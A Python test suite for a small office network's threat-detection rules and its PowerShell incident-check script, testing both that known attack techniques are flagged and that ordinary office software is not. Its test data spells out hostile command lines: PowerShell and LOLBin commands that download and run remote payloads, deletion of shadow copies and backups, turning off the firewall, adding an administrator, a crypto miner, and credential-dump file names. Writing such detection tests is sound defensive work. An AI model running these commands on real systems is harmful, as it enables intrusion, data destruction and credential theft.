"""Known attack techniques - the rules, and that the script really carries them.

Rakesh, 1 Dec: "i want these plus more known malwares trojans and any other patterns to find by it so we can
sure that our network is secure". These are techniques, not signatures. The tests below are mostly about the
other half of that sentence: being sure it does not fire on ordinary office software.
"""
import os
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import nd_threats as T  # noqa: E402

PS1 = os.path.join(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
                   "endpoint", "nd-incident-check.ps1")

CAUGHT = [
    ("startup", "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoA", "lolbin_ps_encoded"),
    ("startup", "powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\"",
     "lolbin_ps_hidden_download"),
    ("startup", "mshta http://192.0.2.5/a.hta", "lolbin_mshta"),
    ("startup", "certutil -urlcache -split -f http://x/a.exe", "lolbin_certutil"),
    ("startup", "bitsadmin /transfer j http://x/a.exe C:\\a.exe", "lolbin_bitsadmin"),
    ("startup", "regsvr32 /s /u /i:http://x/a.sct scrobj.dll", "lolbin_regsvr32"),
    ("startup", "msiexec /i \"https://x/a.msi\" /quiet", "lolbin_msiexec_url"),
    ("startup", "vssadmin.exe delete shadows /all /quiet", "shadow_delete"),
    ("startup", "bcdedit /set {default} recoveryenabled No", "recovery_off"),
    ("startup", "wbadmin delete catalog -quiet", "backup_delete"),
    ("startup", "xmrig.exe -o stratum+tcp://pool.example:4444 -u x", "stratum"),
    ("startup", "net localgroup administrators hacker /add", "new_local_admin"),
    ("startup", "netsh advfirewall set allprofiles state off", "firewall_off"),
    ("startup", "wscript C:\\Users\\x\\AppData\\Roaming\\a.vbs", "script_in_user_folder"),
    ("registry", "Winlogon.Shell = explorer.exe,C:\\Users\\x\\AppData\\evil.exe", "winlogon_shell"),
    ("registry", "Image File Execution Options Debugger C:\\x.exe", "ifeo_debugger"),
    ("registry", "CLSID\\{x}\\InprocServer32 C:\\Users\\x\\AppData\\Local\\a.dll", "com_hijack"),
    ("file", "C:\\Users\\x\\AppData\\Local\\Temp\\lsass.dmp", "lsass_dump"),
    ("file", "C:\\Users\\x\\Downloads\\mimikatz.exe", "cred_tool"),
    ("file", "C:\\Users\\x\\AppData\\Local\\Temp\\sam.save", "hive_copy"),
    ("file", "C:\\ProgramData\\xmrig.exe", "miner_names"),
    ("file", "C:\\Users\\x\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\go.vbs",
     "startup_script"),
]

# real things from Rakesh's own PCs and ordinary office software - none of these may fire
INNOCENT = [
    ("startup", "C:\\Program Files\\TallyPrime\\tally.exe"),
    ("startup", '"C:\\Program Files\\Sophos\\Sophos UI\\Sophos UI.exe"'),
    ("startup", "C:\\Program Files (x86)\\UltraViewer\\UltraViewer_Service.exe"),
    ("startup", '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --no-startup-window'),
    ("startup", "C:\\Users\\x\\AppData\\Local\\Microsoft\\EdgeUpdate\\MicrosoftEdgeUpdateCore.exe"),
    ("startup", "powershell -NoProfile -ExecutionPolicy Bypass -File C:\\ProgramData\\NetworkDoctor\\"
                "networkdoctor-agent.ps1 -Mode background"),
    ("startup", "C:\\Windows\\system32\\rundll32.exe /d acproxy.dll,PerformAutochkOperations"),
    ("startup", "msiexec.exe /i C:\\Windows\\Installer\\update.msi /quiet"),
    ("file", "C:\\Users\\x\\Desktop\\SALARY DATA SEP 2026.xlsx"),
    ("file", "C:\\ProgramData\\Sophos\\AutoUpdate\\Cache\\SophosUpdate.exe"),
    ("file", "C:\\Users\\x\\AppData\\Local\\Programs\\FanAir\\FanAir.exe"),
    ("registry", "Winlogon.Shell = explorer.exe"),
]


class Catches(unittest.TestCase):
    def test_each_known_technique_is_caught(self):
        for where, text, key in CAUGHT:
            keys = [k for k, _, _, _ in T.check(where, text)]
            self.assertIn(key, keys, f"{key} missed on: {text}")

    def test_the_serious_ones_are_serious(self):
        for key in ("lolbin_ps_encoded", "shadow_delete", "lsass_dump", "stratum", "winlogon_shell",
                    "ifeo_debugger", "defender_disabled", "recovery_off", "backup_delete", "cred_tool"):
            self.assertEqual(T.severity(T.BY_KEY[key][1]), "critical", key)


class DoesNotCryWolf(unittest.TestCase):
    def test_nothing_on_his_own_pcs_fires(self):
        for where, text in INNOCENT:
            hits = T.check(where, text)
            self.assertEqual(hits, [], f"false positive on {text}: {[h[0] for h in hits]}")

    def test_our_own_agent_does_not_fire(self):
        self.assertEqual(T.check("startup", "powershell -NoProfile -ExecutionPolicy Bypass -File "
                                            "C:\\ProgramData\\NetworkDoctor\\networkdoctor-agent.ps1"), [])


class EveryRuleExplainsItself(unittest.TestCase):
    def test_each_rule_says_what_and_why(self):
        for key, pts, scope, pattern, what, why in T.RULES:
            self.assertTrue(what and len(what) > 10, key)
            self.assertTrue(why and len(why) > 30, key)      # a reason, not a label
            for one in [x.strip() for x in scope.split(",")]:
                self.assertIn(one, T.scopes(), key)
            self.assertGreaterEqual(pts, 3)

    def test_it_says_plainly_that_it_is_not_an_antivirus(self):
        self.assertIn("not an anti-virus", T.__doc__)

    def test_the_summary_names_the_worst(self):
        hits = T.check("startup", "vssadmin delete shadows /all")
        self.assertIn("critical", T.summary(hits))
        self.assertIn("None of the known", T.summary([]))


class ScriptCarriesTheSameRules(unittest.TestCase):
    """Generated from the Python table, so the two cannot drift apart."""

    def setUp(self):
        with open(PS1, encoding="utf-8") as f:
            self.s = f.read()

    def test_every_rule_is_in_the_script(self):
        for key, pts, scope, pattern, what, why in T.RULES:
            self.assertIn("Key = '%s'" % key, self.s, key)
            self.assertIn("Points = %d" % pts, self.s)

    def test_the_script_actually_uses_them(self):
        self.assertIn("KNOWN ATTACK TECHNIQUES", self.s)
        self.assertIn("function Test-Rules", self.s)
        for scope in ("startup", "registry", "file", "setting"):
            self.assertIn('Test-Rules "%s"' % scope, self.s)

    def test_it_looks_in_the_quiet_corners(self):
        for place in ("Winlogon", "Image File Execution Options", "InprocServer32", "fDenyTSConnections",
                      "Get-NetFirewallProfile", "ExclusionPath"):
            self.assertIn(place, self.s)

    def test_a_normal_winlogon_is_not_reported(self):
        # a Shell of exactly explorer.exe and the stock Userinit must never be reported
        self.assertIn("explorer", self.s)
        self.assertIn("userinit", self.s)
        self.assertIn("if (-not $ok) { Test-Rules \"registry\"", self.s)


def load_tests(loader, tests, pattern):
    s = unittest.TestSuite()
    for c in (Catches, DoesNotCryWolf, EveryRuleExplainsItself, ScriptCarriesTheSameRules):
        s.addTests(loader.loadTestsFromTestCase(c))
    return s


if __name__ == "__main__":
    unittest.main()
